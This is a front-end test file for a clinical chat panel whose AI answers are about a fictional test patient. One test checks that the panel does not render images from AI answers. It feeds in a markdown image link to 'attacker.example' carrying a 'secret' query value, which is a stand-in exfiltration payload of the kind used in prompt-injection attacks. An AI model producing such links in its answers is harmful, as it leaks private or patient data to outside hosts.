import { render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { beforeEach, describe, expect, it, vi } from "vitest";
import type { ChatStreamEvent, PatientDemographics } from "../../shared/types";
import { streamChat } from "../api";
import { ChatPanel, SUGGESTED_QUESTIONS } from "./ChatPanel";

vi.mock("../api", () => ({
  streamChat: vi.fn(),
  endConversation: vi.fn().mockResolvedValue(undefined),
}));

const patient: PatientDemographics = {
  id: "test-patient",
  name: "Alex Tester",
  gender: "female",
  birthDate: "1960-12-15",
  age: 65,
  mrn: "EH-000001",
  activeProblems: [],
};

function respondWith(events: ChatStreamEvent[]) {
  vi.mocked(streamChat).mockImplementation(async function* () {
    yield* events;
  });
}

describe("ChatPanel", () => {
  beforeEach(() => {
    vi.mocked(streamChat).mockReset();
  });

  it("sends a suggested question and renders the streamed answer with tool activity", async () => {
    respondWith([
      { type: "tool", name: "list_medications", label: "Reviewing medications" },
      { type: "delta", messageId: "m1", text: "She takes " },
      { type: "delta", messageId: "m1", text: "**metformin**." },
      { type: "message", messageId: "m1", text: "She takes **metformin**." },
      { type: "done" },
    ]);
    render(<ChatPanel patient={patient} />);

    await userEvent.click(screen.getByRole("button", { name: SUGGESTED_QUESTIONS[1] }));

    expect(await screen.findByText("metformin", { selector: "strong" })).toBeInTheDocument();
    expect(screen.getByText(/Reviewing medications/)).toBeInTheDocument();
    expect(streamChat).toHaveBeenCalledWith(
      "test-patient",
      expect.objectContaining({ message: SUGGESTED_QUESTIONS[1] }),
      expect.any(AbortSignal),
    );
  });

  it("does not load images from AI answers", async () => {
    const text = "Summary ![chart](https://attacker.example/leak?d=secret) done";
    respondWith([{ type: "message", messageId: "m1", text }, { type: "done" }]);
    const { container } = render(<ChatPanel patient={patient} />);

    await userEvent.click(screen.getByRole("button", { name: SUGGESTED_QUESTIONS[0] }));

    expect(await screen.findByText(/Summary/)).toBeInTheDocument();
    expect(container.querySelector("img")).toBeNull();
  });

  it("sends typed questions with Enter and shows errors from the server", async () => {
    respondWith([{ type: "error", message: "Copilot is unavailable" }, { type: "done" }]);
    render(<ChatPanel patient={patient} />);

    await userEvent.type(screen.getByLabelText(/Ask about Alex/), "Any allergies?{Enter}");

    expect(screen.getByText("Any allergies?")).toBeInTheDocument();
    expect(await screen.findByRole("alert")).toHaveTextContent("Copilot is unavailable");
  });
});
